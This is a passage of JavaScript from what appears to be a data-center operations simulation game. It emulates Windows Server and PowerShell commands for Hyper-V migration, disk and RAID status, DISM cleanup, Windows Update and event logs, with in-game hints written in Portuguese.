    if (!to || T.cat(to) !== 'server') return fail("Failed to establish a connection with host '" + dq + "': No such host is known. (0x80072AF9).", 'ObjectNotFound');
    if (to.id === dev.id) return fail('The virtual machine is already on the destination host.', 'InvalidParameter');
    if (!T.hostUp(state, c.env.snap, to)) return fail("Failed to establish a connection with host '" + dq.toUpperCase() + "': The RPC server is unavailable. (0x800706BA).");
    if (!DCT.sim.hw.isWindows(to)) return fail("The Virtual Machine Management Service on the destination host '" + dq.toUpperCase() + "' is not reachable: the host is not running Hyper-V.", 'ServerNotFound');
    if (!V().sameCluster(state, dev.id, to.id)) { fail("Failed to establish a connection with host '" + dq.toUpperCase() + "': No credentials are available in the security package (0x8009030E)."); return c.note('(os hosts não estão no mesmo cluster: sem delegação Kerberos nem rede de migração. Crie o cluster na tela Virtualização)'); }
    if (V().cpuVendor(dev) !== V().cpuVendor(to)) return fail("The virtual machine '" + vms().name(state, list[0]) + "' is using processor-specific features not supported on physical computer '" + dq.toUpperCase() + "'. To allow for migration of this virtual machine to physical computers with different processors, modify the virtual machine settings to limit the processor features used by the virtual machine.", 'OperationFailed');
    for (const v of list) {
      const st = vms().state(state, v);
      const live = st === 'running';
      if (live && !V().cephOf(state, dev.id) && !c.P.IncludeStorage) { fail("Migration did not succeed. The virtual machine '" + vms().name(state, v) + "' has storage that is not shared with the destination. Use -IncludeStorage with -DestinationStoragePath to move it.", 'InvalidState'); continue; }
      if (V().migrationOf(state, v.id)) { fail('A migration operation is already in progress for this virtual machine.', 'InvalidState'); continue; }
      const res = V().migrate(state, v.id, to.id, { live, snap: c.env.snap });
      if (!res.ok) { fail(/recursos/.test(res.msg) ? "Not enough memory in the system to start the virtual machine '" + vms().name(state, v) + "' on '" + dq.toUpperCase() + "'." : res.msg, 'OperationFailed'); continue; }
      c.env.refreshSnap();
      c.note('(migração em andamento, ~' + V().fmtH(res.hours) + (res.mode === 'cold' ? ', VM parada até terminar' : ', VM segue rodando') + ')');
    }
  }, Object.assign({ syn: 'Migra VM para outro host do cluster: Move-VM vm srv-02' }, HV));

  // =====================================================================
  // Discos e armazenamento
  // =====================================================================
  const raidTool = T.linux && T.linux.DISTRO ? (dev) => (EQ[dev.model].vendor === 'Dell' ? 'perccli64' : 'storcli64') : () => 'storcli64';
  function vdHealth(env) {
    const slots = T.linux.diskSlots(env.state, env.dev).slots;
    if (slots.some((s) => s === 'Offln' || s === 'Failed') && slots.filter((s) => s !== 'Onln').length > 1) return { h: 'Unhealthy', op: 'Lost Communication' };
    if (slots.some((s) => s !== 'Onln')) return { h: 'Warning', op: slots.some((s) => s === 'Rbld') ? 'In Service' : 'Degraded' };
    return { h: 'Healthy', op: 'OK' };
  }
  def('Get-PSDrive', 'Name:0 PSProvider Scope LiteralName', (c) => {
    const u = T.linux.diskUsage(c.state, c.dev);
    const free = Math.max(0, u.rootGB - u.used);
    const all = [['Alias', null, null, 'Alias', ''], ['C', u.used, free, 'FileSystem', 'C:\\'], ['Cert', null, null, 'Certificate', '\\'], ['Env', null, null, 'Environment', ''], ['Function', null, null, 'Function', ''], ['HKCU', null, null, 'Registry', 'HKEY_CURRENT_USER'], ['HKLM', null, null, 'Registry', 'HKEY_LOCAL_MACHINE'], ['Variable', null, null, 'Variable', ''], ['WSMan', null, null, 'WSMan', '']];
    let list = all;
    if (c.P.Name != null) { const re = toList(c.P.Name).map((x) => wildRe(fmtValue(x).replace(/:$/, ''))); list = all.filter((d) => re.some((x) => x.test(d[0]))); if (!list.length) return c.err({ msg: "Cannot find drive. A drive with the name '" + fmtValue(c.P.Name) + "' does not exist.", kind: 'ObjectNotFound', target: fmtValue(c.P.Name), exc: 'DriveNotFoundException', id: 'GetLocationNoMatchingDrive' }); }
    if (c.P.PSProvider != null) list = list.filter((d) => lower(d[3]) === lower(c.P.PSProvider));
    for (const [n, used, fr, prov, root] of list) c.out(obj('System.Management.Automation.PSDriveInfo', { Name: n, Used: used == null ? null : Math.round(used * GB), Free: fr == null ? null : Math.round(fr * GB), Provider: prov, Root: root, CurrentLocation: n === 'C' ? c.env.ctx.cwd.replace(/^C:\\/i, '') : '', Description: n === 'C' ? '' : '' }, { __full: n === 'C' && u.full }));
    if (list.some((d) => d[0] === 'C') && u.full) c.note('(C: está 100% cheio: o Hyper-V pausou as VMs (Paused-Critical). Limpe com Dism /Online /Cleanup-Image /StartComponentCleanup ou apague os CbsPersist_*.cab em C:\\Windows\\Logs\\CBS)');
  }, { alias: 'gdr', syn: 'Espaço usado/livre: Get-PSDrive C' });
  const gb2 = (b) => (b == null ? '' : (b / GB).toFixed(2));
  VIEWS['System.Management.Automation.PSDriveInfo'] = { table: [col('Name', 'Name', 'l', 10), col('Used (GB)', (o) => gb2(o.Used), 'r', 14), col('Free (GB)', (o) => gb2(o.Free), 'r', 13), col('Provider', 'Provider', 'l', 13), col('Root', 'Root', 'l', 50), col('CurrentLocation', 'CurrentLocation', 'r', 15)], cls: (o) => (o.__full ? 'warn' : null) };
  const hsize = (b) => { const u = ['B', 'KB', 'MB', 'GB', 'TB', 'PB']; let i = 0; let v = b; while (v >= 1024 && i < u.length - 1) { v /= 1024; i++; } return (i ? v.toFixed(2) : String(v)) + ' ' + u[i]; };
  def('Get-Volume', 'DriveLetter:0 FileSystemLabel Path ObjectId CimSession', (c) => {
    const u = T.linux.diskUsage(c.state, c.dev);
    const vd = vdHealth(c.env);
    const rows = [{ DriveLetter: 'C', FriendlyName: '', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: u.full ? 'Warning' : vd.h === 'Healthy' ? 'Healthy' : vd.h, OperationalStatus: vd.h === 'Unhealthy' ? 'Unknown' : 'OK', SizeRemaining: Math.round(Math.max(0, u.rootGB - u.used) * GB), Size: Math.round(u.rootGB * GB) }, { DriveLetter: null, FriendlyName: 'Recovery', FileSystemType: 'NTFS', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: 100892672, Size: 627044352 }, { DriveLetter: null, FriendlyName: '', FileSystemType: 'FAT32', DriveType: 'Fixed', HealthStatus: 'Healthy', OperationalStatus: 'OK', SizeRemaining: 73400320, Size: 100663296 }];
    let list = rows;
    if (c.P.DriveLetter != null) { list = rows.filter((r) => r.DriveLetter && lower(r.DriveLetter) === lower(fmtValue(c.P.DriveLetter)).replace(/:$/, '')); if (!list.length) return c.err({ msg: "No MSFT_Volume objects found with property 'DriveLetter' equal to '" + fmtValue(c.P.DriveLetter) + "'.  Verify the value of the property and retry.", cat: 'ObjectNotFound: (' + fmtValue(c.P.DriveLetter) + ':Char) [Get-Volume], CimJobException', id: 'CmdletizationQuery_NotFound_DriveLetter,Get-Volume' }); }
    for (const r of list) c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_Volume', r));
  }, { syn: 'Volumes (C:, Recovery, EFI)' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_Volume'] = { table: [col('DriveLetter', 'DriveLetter', 'l', 11), col('FriendlyName', 'FriendlyName', 'l', 12), col('FileSystemType', 'FileSystemType', 'l', 14), col('DriveType', 'DriveType', 'l', 9), col('HealthStatus', 'HealthStatus', 'l', 12), col('OperationalStatus', 'OperationalStatus', 'l', 17), col('SizeRemaining', (o) => hsize(o.SizeRemaining), 'r', 13), col('Size', (o) => hsize(o.Size), 'r', 9)], cls: (o) => (o.HealthStatus !== 'Healthy' ? 'warn' : null) };
  function vdName(dev) { return T.linux.CONTROLLER ? (T.linux.CONTROLLER[dev.model] || 'MegaRAID') : 'MegaRAID'; }
  def('Get-Disk', 'Number:0 FriendlyName SerialNumber UniqueId Path CimSession', (c) => {
    const dev = c.dev;
    const sp = DCT.sim.hw.specs(dev);
    const vd = vdHealth(c.env);
    const ctl = vdName(dev);
    const ven = EQ[dev.model].vendor;
    const fn = (ven === 'Dell' ? 'DELL ' : ven === 'HPE' ? 'HPE ' : 'Broadcom ') + ctl.replace(/^(Dell |HPE )/, '').slice(0, 18);
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_Disk', { Number: 0, FriendlyName: fn, SerialNumber: '00' + T.code('vd' + dev.id, 30, '0123456789abcdef'), HealthStatus: vd.h, OperationalStatus: vd.h === 'Unhealthy' ? 'No Media' : 'Online', TotalSize: Math.round(sp.storageGB * GB), PartitionStyle: 'GPT', BusType: 'RAID', IsBoot: true, IsSystem: true, NumberOfPartitions: 4 }));
  }, { syn: 'Discos vistos pelo Windows (o disco virtual da controladora RAID)' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_Disk'] = { table: [col('Number', 'Number', 'l', 6), col('Friendly Name', 'FriendlyName', 'l', 22), col('Serial Number', 'SerialNumber', 'l', 32), col('HealthStatus', 'HealthStatus', 'l', 12), col('OperationalStatus', 'OperationalStatus', 'l', 17), col('Total Size', (o) => hsize(o.TotalSize), 'r', 10), col('Partition Style', 'PartitionStyle')], cls: (o) => (o.HealthStatus !== 'Healthy' ? 'warn' : null) };
  def('Get-PhysicalDisk', 'FriendlyName:0 SerialNumber UniqueId Usage HealthStatus CimSession', (c) => {
    const dev = c.dev;
    const sp = DCT.sim.hw.specs(dev);
    const vd = vdHealth(c.env);
    c.out(obj('Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_PhysicalDisk', { DeviceId: 0, FriendlyName: vdName(dev), SerialNumber: '00' + T.code('vd' + dev.id, 30, '0123456789abcdef'), MediaType: 'Unspecified', CanPool: false, OperationalStatus: vd.op, HealthStatus: vd.h, Usage: 'Auto-Select', Size: Math.round(sp.storageGB * GB), BusType: 'RAID' }));
    c.note('(com controladora RAID o Windows só enxerga o disco virtual; o estado de cada disco físico está em ' + raidTool(dev) + ' /c0 show)');
  }, { syn: 'Discos físicos (atrás da RAID, use perccli64/storcli64)' });
  VIEWS['Microsoft.Management.Infrastructure.CimInstance#ROOT/Microsoft/Windows/Storage/MSFT_PhysicalDisk'] = { table: [col('Number', 'DeviceId', 'l', 6), col('FriendlyName', 'FriendlyName', 'l', 22), col('SerialNumber', 'SerialNumber', 'l', 32), col('MediaType', 'MediaType', 'l', 11), col('CanPool', 'CanPool', 'l', 7), col('OperationalStatus', 'OperationalStatus', 'l', 17), col('HealthStatus', 'HealthStatus', 'l', 12), col('Usage', 'Usage', 'l', 11), col('Size', (o) => hsize(o.Size), 'r', 9)], cls: (o) => (o.HealthStatus !== 'Healthy' ? 'warn' : null) };
  def('Get-Partition', 'DiskNumber:0 PartitionNumber DriveLetter', (c) => {
    const sp = DCT.sim.hw.specs(c.dev);
    const rows = [[1, '', 1048576, 104857600, 'System'], [2, '', 105906176, 16777216, 'Reserved'], [3, 'C', 122683392, Math.round((sp.storageGB - 0.8) * GB), 'Basic'], [4, '', Math.round((sp.storageGB - 0.6) * GB), 627048448, 'Recovery']];
    c.out(obj('Format', {}, { __fmt: ['', '', '   DiskPath: \\\\?\\scsi#disk&ven_' + (EQ[c.dev.model].vendor === 'Dell' ? 'dell' : 'broadcm') + '&prod_' + vdName(c.dev).toLowerCase().replace(/\W+/g, '_').slice(0, 16) + '#5&' + T.code('dp' + c.dev.id, 8, '0123456789abcdef') + '&0&000000#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}', '', 'PartitionNumber  DriveLetter Offset                                        Size Type', '---------------  ----------- ------                                        ---- ----'].concat(rows.map(([n, d, off, sz, t]) => pad(String(n), 17) + pad(d, 12) + pad(String(off), 38) + lpad(hsize(sz), 13) + ' ' + t), ['']) }));
  }, { syn: 'Partições do disco' });
  def('Get-StorageReliabilityCounter', 'PhysicalDisk Disk', (c) => {
    c.out(obj('MSFT_StorageReliabilityCounter', { DeviceId: 0, Temperature: 0, ReadErrorsUncorrected: 0, Wear: 0, PowerOnHours: null }));
    c.note('(atrás da controladora RAID os contadores SMART não chegam ao Windows: use ' + raidTool(c.dev) + ' /c0/eall/sall show all)');
  }, { syn: 'SMART (limitado atrás de RAID)' });
  native('perccli64 storcli64 perccli storcli', (c) => {
    const tool = lower(c.spec.name).replace(/\.exe$/, '');
    const want = raidTool(c.dev);
    if (tool.replace(/64$/, '') !== want.replace(/64$/, '')) { c.R.onNotFound(c.spec.name); c.exit = 1; return; }
    const buf = [];
    const push = (t, cl) => buf.push(cl ? { t: String(t), c: cl } : String(t));
    const e2 = Object.assign({}, c.env, { out: push, err: (t) => push(t, 'err'), ok: (t) => push(t, 'ok'), warn: (t) => push(t, 'warn'), dim: (t) => push(t, 'dim'), hl: (t) => push(t, 'hl'), lines: (arr, cl) => { for (const l of arr) push(typeof l === 'string' ? l : l.t, cl || (typeof l === 'string' ? null : l.c)); } });
    try { T.bash.run1(e2, [want].concat(c.argv)); } catch (e) { push('Error: ' + e.message, 'err'); }
    for (const l of buf) {
      const t = (typeof l === 'string' ? l : l.t).replace(/Operating system = .*/, 'Operating system = Windows Server 2025');
      if (typeof l !== 'string' && l.c === 'dim') c.note(t); else c.out(t);
    }
  });
  delete P.NATIVE.perccli; delete P.NATIVE.storcli;
  native('Dism', (c) => {
    const a = c.argv.map(lower);
    const head = ['', 'Deployment Image Servicing and Management tool', 'Version: ' + W.BUILD + '.1150', ''];
    if (!a.length || a.includes('/?')) { c.outAll(head.concat(['DISM.exe [dism_options] {Imaging_command} [<Imaging_arguments>]', 'DISM.exe {/Image:<path_to_offline_image> | /Online} [dism_options]', '         {servicing_command} [<servicing_arguments>]', '', 'DESCRIPTION:', '', '  DISM enumerates, installs, uninstalls, configures, and updates features', '  and packages in Windows images.'])); return; }
    if (!a.includes('/online')) { c.outAll(head.concat(['Error: 87', '', 'The ' + (c.argv[0] || '') + ' option is unknown.', 'For more information, refer to the help by running DISM.exe /?.', '', 'The DISM log file can be found at C:\\Windows\\Logs\\DISM\\dism.log'])); c.exit = 87; return; }
    c.outAll(head.concat(['Image Version: ' + W.BUILD + '.' + W.UBR(c.dev), '']));
    if (a.includes('/get-features')) { c.outAll(['Features listing for package : Microsoft-Windows-Foundation-Package~31bf3856ad364e35~amd64~~10.0.26100.1', '', 'Feature Name : Microsoft-Hyper-V', 'State : Enabled', '', 'Feature Name : Microsoft-Windows-Subsystem-Linux', 'State : Disabled', '', 'The operation completed successfully.']); return; }
    if (!a.includes('/cleanup-image')) { c.outAll(['Error: 87', '', 'The option is unknown.', 'For more information, refer to the help by running DISM.exe /?.']); c.exit = 87; return; }
    if (a.includes('/analyzecomponentstore')) {
      const u = T.linux.diskUsage(c.state, c.dev);
      c.outAll(['[==========================100.0%==========================]', '', 'Component Store (WinSxS) information:', '', 'Windows Explorer Reported Size of Component Store : ' + (9.6 + u.journal * 0.3).toFixed(2) + ' GB', '', 'Actual Size of Component Store : ' + (8.4 + u.journal * 0.3).toFixed(2) + ' GB', '', '    Shared with Windows : 5.71 GB', '    Backups and Disabled Features : ' + (2.1 + u.journal * 0.3).toFixed(2) + ' GB', '    Cache and Temporary Data : ' + (0.4 + u.journal * 0.7).toFixed(2) + ' GB', '', 'Date of Last Cleanup : ' + (c.dev._vacuumed ? P.fmtDate(P.kOf(c.dev._vacuumed), 'yyyy-MM-dd HH:mm:ss') : '2024-04-01 06:11:03'), '', 'Number of Reclaimable Packages : ' + (u.journal > 2 ? 4 : 0), 'Component Store Cleanup Recommended : ' + (u.journal > 2 ? 'Yes' : 'No'), '', 'The operation completed successfully.']);
      return;
    }
    if (a.includes('/scanhealth') || a.includes('/checkhealth')) { c.outAll(['[==========================100.0%==========================] No component store corruption detected.', 'The operation completed successfully.']); return; }
    if (a.includes('/restorehealth')) { if (!(c.env.snap && c.env.snap.net.internetUp)) { c.outAll(['[==========================100.0%==========================]', '', 'Error: 0x800f081f', '', 'The source files could not be found.', 'Use the "Source" option to specify the location of the files that are required to restore the feature.']); c.exit = 0x800f081f; return; } c.outAll(['[==========================100.0%==========================] The restore operation completed successfully.', 'The operation completed successfully.']); return; }
    if (!a.includes('/startcomponentcleanup')) { c.outAll(['Error: 87', '', 'The cleanup-image option is unknown.', 'For more information, refer to the help by running DISM.exe /?.']); c.exit = 87; return; }
    c.out('[==========================100.0%==========================]');
    const freed = DCT.sim.incidents.freeDisk(c.state, c.dev.id);
    c.dev._vacuumed = c.state.time.hour;
    c.out('The operation completed successfully.');
    if (freed) c.note('(WinSxS e logs do CBS limpos: C: tem espaço de novo. As VMs continuam pausadas até Resume-VM)');
  });
  native('chkdsk', (c) => { c.outAll(['The type of the file system is NTFS.', '', 'WARNING!  /F parameter not specified.', 'Running CHKDSK in read-only mode.', '', 'Stage 1: Examining basic file system structure ...', '  ' + (400000 + hash('fr' + c.dev.id) % 90000) + ' file records processed.', 'File verification completed.', '', 'Windows has scanned the file system and found no problems.', 'No further action is required.']); });
  native('fsutil', (c) => {
    if (lower(c.argv[0]) === 'volume' && /^diskfree$/i.test(c.argv[1] || '')) { const u = T.linux.diskUsage(c.state, c.dev); const fr = Math.round(Math.max(0, u.rootGB - u.used) * GB); c.outAll(['Total free bytes                :  ' + fr.toLocaleString('en-US') + ' (' + hsize(fr) + ')', 'Total bytes                     :  ' + Math.round(u.rootGB * GB).toLocaleString('en-US') + ' (' + hsize(u.rootGB * GB) + ')', 'Total quota free bytes          :  ' + fr.toLocaleString('en-US') + ' (' + hsize(fr) + ')']); return; }
    c.outAll(['---- Commands Supported ----', '', 'behavior          Control file system behavior', 'file              File specific commands', 'fsinfo            File system information', 'volume            Volume management']);
  });

  // =====================================================================
  // Windows Update (módulo PSWindowsUpdate)
  // =====================================================================
  const KB = { 'openssh-server': ['KB5041585', 'Security Update for OpenSSH for Windows (CVE-2024-6387)'], 'linux-image-generic': ['KB5048667', '2026-12 Cumulative Update for Microsoft server operating system version 24H2 for x64-based Systems'], 'libvirt-daemon-system': ['KB5042881', 'Security Update for Hyper-V Virtual Machine Management Service'] };
  const kbOf = (p) => ({ kb: (KB[p] || ['KB' + (5040000 + hash(p) % 9000), p])[0], title: (KB[p] || [0, p])[1] });
  function pendingKbs(env) {
    const S = SEC(), SD = DCT.data.security;
    const pend = S.ensure(env.state).advisories.filter((a) => S.hostStatus(env.state, a, env.dev.id) === 'vulnerable');
    return [...new Set(pend.map((a) => SD.advisories[a.kind].pkg))].map((p) => Object.assign({ pkg: p }, kbOf(p)));
  }
  const kbSize = (kb) => (kb === 'KB5048667' ? '1GB' : (40 + hash(kb) % 900) + 'MB');
  def('Get-WindowsUpdate', 'KBArticleID|KB Title MicrosoftUpdate! Install! AcceptAll! IgnoreReboot! AutoReboot! ComputerName', (c) => {
    if (!(c.env.snap && c.env.snap.net.internetUp)) return c.err({ msg: '[' + host(c.dev) + '] Unable to connect to the remote server', cat: 'NotSpecified: (:) [Get-WindowsUpdate], Exception', id: 'System.Exception,PSWindowsUpdate.GetWindowsUpdate' });
    const list = pendingKbs(c.env);
    if (c.P.Install) return installUpdates(c, list);
    for (const k of list) c.out(obj('PSWindowsUpdate.WindowsUpdate', { ComputerName: host(c.dev), Status: '-------', KB: k.kb, Size: kbSize(k.kb), Title: k.title }));
  }, { mod: 'PSWindowsUpdate', fq: '', src: 'PSWindowsUpdate', ver: '2.2.1.5', syn: 'Atualizações pendentes (módulo PSWindowsUpdate)' });
  VIEWS['PSWindowsUpdate.WindowsUpdate'] = { table: [col('ComputerName', 'ComputerName', 'l', 12), col('Status', 'Status', 'l', 10), col('KB', 'KB', 'l', 11), col('Size', 'Size', 'r', 5), col('Title', 'Title')], cls: () => 'warn' };
  function installUpdates(c, list) {
    if (!list.length) return;
    if (!c.P.AcceptAll && c.P.KBArticleID == null) {
      c.host('');
      c.host('Confirm');
      c.host('Are you sure you want to perform this action?');
      c.host('Performing the operation "(' + P.dShort(c.env.now()) + ' ' + P.tLong(c.env.now()) + ') ' + (list[0] ? list[0].title : '') + '[' + (list[0] ? kbSize(list[0].kb) : '') + ']" on target "' + host(c.dev) + '".');
      c.note('(o PSWindowsUpdate pergunta para cada atualização: use -AcceptAll para instalar todas sem perguntar)');
      return;
    }
    const kbArg = c.P.KBArticleID;
    const want = kbArg != null ? list.filter((k) => toList(kbArg).some((x) => lower(k.kb) === lower(x) || lower('kb' + fmtValue(x)) === lower(k.kb))) : list;
    if (!want.length) return;
    let reboot = false;
    const lines = ['', 'X ComputerName Result     KB          Size Title', '- ------------ ------     --          ---- -----'];
    for (const k of want) lines.push('1 ' + pad(host(c.dev), 12) + ' Accepted   ' + pad(k.kb, 11) + ' ' + lpad(kbSize(k.kb), 5) + ' ' + k.title);
    for (const k of want) lines.push('2 ' + pad(host(c.dev), 12) + ' Downloaded ' + pad(k.kb, 11) + ' ' + lpad(kbSize(k.kb), 5) + ' ' + k.title);
    for (const k of want) {
      const done = SEC().aptUpgrade(c.state, c.dev.id, k.pkg);
      lines.push({ t: '3 ' + pad(host(c.dev), 12) + ' Installed  ' + pad(k.kb, 11) + ' ' + lpad(kbSize(k.kb), 5) + ' ' + k.title, c: 'ok' });
      if (done.some((d) => d.reboot)) reboot = true;
    }
    lines.push('');
    c.out(obj('Format', {}, { __fmt: lines }));
    if (reboot) {
      if (c.P.AutoReboot) return c.note('(-AutoReboot: reinicie com Restart-Computer -Force — o jogo não reinicia sozinho para não derrubar VMs sem aviso)');
      if (!c.P.IgnoreReboot) c.warn('Reboot is required to complete Installation. You can use -AutoReboot switch.');
      c.note('(a atualização cumulativa só vale depois de Restart-Computer -Force; as VMs param ~1 h: migre-as antes se puder)');
    }
  }
  def('Install-WindowsUpdate', 'KBArticleID|KB Title MicrosoftUpdate! AcceptAll! IgnoreReboot! AutoReboot! Install! ComputerName', (c) => {
    if (!(c.env.snap && c.env.snap.net.internetUp)) return c.err({ msg: '[' + host(c.dev) + '] Unable to connect to the remote server', cat: 'NotSpecified: (:) [Get-WindowsUpdate], Exception', id: 'System.Exception,PSWindowsUpdate.GetWindowsUpdate' });
    installUpdates(c, pendingKbs(c.env));
  }, { mod: 'PSWindowsUpdate', fq: '', src: 'PSWindowsUpdate', ver: '2.2.1.5', syn: 'Instala atualizações: Install-WindowsUpdate -AcceptAll' });
  def('Get-WUHistory', 'Last<int> MaxDate', (c) => {
    for (const h of W.hotfixes(c.env).slice().reverse()) c.out(obj('PSWindowsUpdate.History', { ComputerName: host(c.dev), Operationname: 'Installation', Result: 'Succeeded', Date: P.mkDate(h.at, 1200), Title: h.id === 'KB5048667' ? KB['linux-image-generic'][1] : h.desc + ' (' + h.id + ')' }));
  }, { mod: 'PSWindowsUpdate', fq: '', src: 'PSWindowsUpdate', syn: 'Histórico do Windows Update' });
  VIEWS['PSWindowsUpdate.History'] = { table: [col('ComputerName', 'ComputerName', 'l', 12), col('Operationname', 'Operationname', 'l', 13), col('Result', 'Result', 'l', 10), col('Date', 'Date', 'l', 22), col('Title', 'Title')] };
  def('Get-WindowsUpdateLog', 'LogPath', (c) => { c.host('Converting C:\\Windows\\logs\\WindowsUpdate into ' + W.HOME + '\\Desktop\\WindowsUpdate.log ...'); c.fs.write(W.HOME + '\\Desktop\\WindowsUpdate.log', ['WindowsUpdate.log generated from ETW traces'], false); c.host('WindowsUpdate.log written to ' + W.HOME + '\\Desktop\\WindowsUpdate.log'); }, { syn: 'Gera o WindowsUpdate.log' });
  def('Get-WindowsFeature', 'Name:0 ComputerName', (c) => {
    const ws = W.winState(c.env);
    const clustered = !!(V() && V().clusterOf(c.state, c.dev.id));
    const F = [[0, 'Active Directory Certificate Services', 'AD-Certificate', 0], [0, 'Active Directory Domain Services', 'AD-Domain-Services', 0], [0, 'DHCP Server', 'DHCP', 0], [0, 'DNS Server', 'DNS', 0], [0, 'File and Storage Services', 'FileAndStorage-Services', 1], [1, 'File and iSCSI Services', 'File-Services', 1], [2, 'File Server', 'FS-FileServer', 1], [1, 'Storage Services', 'Storage-Services', 1], [0, 'Hyper-V', 'Hyper-V', 1], [0, 'Web Server (IIS)', 'Web-Server', 0], [0, 'Windows Server Update Services', 'UpdateServices', 0], [0, '.NET Framework 4.8 Features', 'NET-Framework-45-Features', 1], [1, '.NET Framework 4.8', 'NET-Framework-45-Core', 1], [0, 'Failover Clustering', 'Failover-Clustering', clustered ? 1 : 0], [0, 'Multipath I/O', 'Multipath-IO', 0], [0, 'Remote Server Administration Tools', 'RSAT', 1], [1, 'Role Administration Tools', 'RSAT-Role-Tools', 1], [2, 'Hyper-V Management Tools', 'RSAT-Hyper-V-Tools', 1], [3, 'Hyper-V Module for Windows PowerShell', 'Hyper-V-PowerShell', 1], [0, 'Telnet Client', 'Telnet-Client', 0], [0, 'Windows Defender Antivirus', 'Windows-Defender', 1], [0, 'Windows PowerShell', 'PowerShellRoot', 1], [1, 'Windows PowerShell 5.1', 'PowerShell', 1], [0, 'WoW64 Support', 'WoW64-Support', 1], [0, 'Storage Replica', 'Storage-Replica', 0], [0, 'SNMP Service', 'SNMP-Service', 0]];
    const re = c.P.Name != null ? toList(c.P.Name).map((x) => wildRe(fmtValue(x))) : null;
    for (const [lvl, disp, name, on] of F) {
      if (re && !re.some((r) => r.test(name))) continue;
      const inst = ws.feat[name] != null ? ws.feat[name] : !!on;
      c.out(obj('Microsoft.Windows.ServerManager.Commands.Feature', { DisplayName: disp, Name: name, InstallState: inst ? 'Installed' : 'Available', Installed: inst, FeatureType: lvl ? 'Role Service' : 'Feature', Depth: lvl + 1 }));
    }
  }, { syn: 'Funções e recursos do Windows Server' });
  VIEWS['Microsoft.Windows.ServerManager.Commands.Feature'] = { custom: (grp) => ['', 'Display Name                                            Name                       Install State', '------------                                            ----                       -------------'].concat(grp.map((f) => pad(' '.repeat((f.Depth - 1) * 4) + '[' + (f.Installed ? 'X' : ' ') + '] ' + f.DisplayName, 56) + pad(f.Name, 27) + lpad(f.InstallState, 13)), ['']) };
  def('Install-WindowsFeature', 'Name:0 IncludeManagementTools! IncludeAllSubFeature! Restart! Source ComputerName', (c) => {
    const ws = W.winState(c.env);
    const names = toList(c.P.Name).map(fmtValue);
    for (const n of names) ws.feat[n] = true;
    c.out(obj('Microsoft.Windows.ServerManager.Commands.FeatureOperationResult', { Success: true, 'Restart Needed': 'No', 'Exit Code': 'Success', 'Feature Result': '{' + names.join(', ') + '}' }));
  }, { alias: 'Add-WindowsFeature', syn: 'Instala recurso' });
  def('Uninstall-WindowsFeature', 'Name:0 Restart! Remove! ComputerName', (c) => {
    const names = toList(c.P.Name).map(fmtValue);
    if (names.some((n) => /hyper-v$/i.test(n))) return c.note('(o NOC não deixa remover o Hyper-V de um host com VMs de clientes)');
    const ws = W.winState(c.env);
    for (const n of names) ws.feat[n] = false;
    c.out(obj('Microsoft.Windows.ServerManager.Commands.FeatureOperationResult', { Success: true, 'Restart Needed': 'Yes', 'Exit Code': 'SuccessRestartRequired', 'Feature Result': '{' + names.join(', ') + '}' }));
  }, { alias: 'Remove-WindowsFeature', syn: 'Remove recurso' });
  VIEWS['Microsoft.Windows.ServerManager.Commands.FeatureOperationResult'] = { table: [col('Success', 'Success', 'l', 7), col('Restart Needed', 'Restart Needed', 'l', 14), col('Exit Code', 'Exit Code', 'l', 14), col('Feature Result', 'Feature Result')] };

  // =====================================================================
  // Log de eventos
  // =====================================================================
  /** Eventos do host no formato do Windows, do mais novo para o mais velho. */
  function events(env) {
    const { state, dev } = env;
    const out = [];
    const vmName = (cid) => { const c = state.contracts.find((x) => x.id === cid); return c ? vms().name(state, c) : 'tnt-desconhecida'; };
    const add = (h, s, log, src, id, lvl, msg) => out.push({ h, s: s % 3600, log, src, id, lvl, msg });
    const boot = dev.bootAt != null ? dev.bootAt : 0;
    add(boot, 12, 'System', 'EventLog', 6005, 'Information', 'The Event log service was started.');
    add(boot, 10, 'System', 'Microsoft-Windows-Kernel-General', 12, 'Information', 'The operating system started at system time ' + P.fmtDate(P.kOf(boot, 10), 'yyyy-MM-ddTHH:mm:ss') + '.5000000Z.');
    add(boot, 48, 'System', 'Microsoft-Windows-Hyper-V-VmSwitch', 233, 'Information', "The operation 'Create' succeeded on nic 'External' (Friendly Name: External).");
    for (let d = 1; d <= 3; d++) {
      const h = state.time.hour - d * 24 + 3;
      if (h < boot) continue;
      add(h, 300 + d, 'System', 'Microsoft-Windows-Time-Service', 35, 'Information', 'The time service is now synchronizing the system time with the time source DC01.dc.local (ntp.d|10.0.0.250:123->10.0.0.10:123).');
      add(h + 1, 900 + d, 'System', 'Service Control Manager', 7040, 'Information', 'The start type of the Background Intelligent Transfer Service service was changed from demand start to auto start.');
      add(h + 2, 1200 + d, 'Application', 'Microsoft-Windows-Security-SPP', 16384, 'Information', 'Successfully scheduled Software Protection service for re-start at ' + P.fmtDate(P.kOf(h + 26), 'yyyy-MM-ddTHH:mm:ssZ') + '. Reason: RulesEngine.');
    }
    for (const ev of state.syslog[dev.id] || []) {
      const h = ev.h, s = hash('ev' + h + ev.ev) % 3600;
      switch (ev.ev) {
        case 'link-down': case 'link-up': {
          const ifc = DCT.sim.dcim.ifaceOf(dev, ev.iface);
          if (!ifc || ifc.mgmt) break;
          const k = DCT.sim.dcim.interfaces(dev).filter((i) => !i.mgmt).indexOf(ifc);
          const d = nicDesc(dev, ifc, k);
          const src = ifc.mbps >= 100000 ? 'mlx5' : ifc.mbps >= 25000 ? 'icea' : ifc.mbps >= 10000 ? 'i40ea' : 'e1rexpress';
          if (ev.ev === 'link-down') add(h, s, 'System', src, 27, 'Warning', d + '\r\n Network link is disconnected.');
          else add(h, s, 'System', src, 32, 'Information', d + '\r\n Network link has been established at ' + (ifc.mbps >= 1000 ? ifc.mbps / 1000 + 'Gbps' : ifc.mbps + 'Mbps') + ' full duplex.');
